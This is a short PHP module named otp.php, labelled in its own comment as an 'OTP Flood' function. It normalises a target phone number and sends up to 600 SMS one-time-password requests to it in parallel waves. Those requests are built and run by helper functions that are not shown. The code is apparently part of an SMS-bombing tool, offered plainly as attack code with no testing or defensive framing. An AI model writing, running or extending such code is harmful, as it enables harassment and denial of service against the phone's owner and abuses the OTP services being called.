<?php
// otp.php — OTP Flood. extra1=rounds, extra2=threads

declare(strict_types=1);

function mod_otp_run(string $target, string $roundsRaw, string $threadsRaw, string $mode): array {
    $phone   = cfg_normalize_phone($target);
    $rounds  = max(1, (int)($roundsRaw !== '' ? $roundsRaw : 2));
    $threads = max(1, min(200, (int)($threadsRaw !== '' ? $threadsRaw : 20)));
    $total   = min($rounds * $threads, 600);

    $reqs = build_sms_requests($phone, $total);
    return run_waves($reqs, $mode);
}